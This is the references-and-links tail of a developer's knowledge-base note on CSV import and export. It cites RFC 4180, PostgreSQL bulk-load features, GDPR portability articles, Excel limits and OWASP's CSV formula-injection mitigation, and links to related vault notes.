## Real-world references
- HubSpot and Mailchimp import flows: mapping screen, consent confirmation for marketing lists, error files.
- Stripe Data and Sigma exports; Shopify product CSV templates with documented columns.
- Google Takeout: multi-service zip with per-product folders — a portability export model.
- OWASP "CSV Injection" page — formula-injection guidance.

## Sources
- RFC 4180 (CSV format, CRLF line endings, quoting) — stable.
- OWASP CSV Injection guidance — leading characters `=`, `+`, `-`, `@`, tab, CR; quote-prefix mitigation.
- PostgreSQL docs: `COPY`, `INSERT ... ON CONFLICT` — stable.
- GDPR Arts. 12, 15, 20 (deadlines and portability); CCPA/CPRA regulations — from prior vault research ([[GDPR and Data Protection for Small Apps]]).
- Microsoft Excel specifications and limits — 1,048,576 rows × 16,384 columns per sheet.

## Related
- [[Backend & Data MOC]] · [[Background Jobs and Queues]] · [[File Storage and CDNs]] · [[Schema Design Indexes and Migrations]] · [[Databases SQL Engines and NoSQL]]
- [[API Styles and Realtime]] · [[API Security Hardening Checklist]] · [[Admin Back-Office]] · [[Multi-Tenant and Team Accounts]]
- [[GDPR and Data Protection for Small Apps]] · [[Licence Server and Activation Backend]] · [[Notification System Backend - Inbox, Preferences and Fan-out]]
- [[Data Tables, Filters and Dashboards in React]] · [[Forms and Validation with React Hook Form and Zod]] · [[Data Formats and Serialisation Cheat Sheet]] · [[Falsehoods and Pitfalls - Time, Text, Numbers and Files]] · [[Vault Formats and Import-Export]]
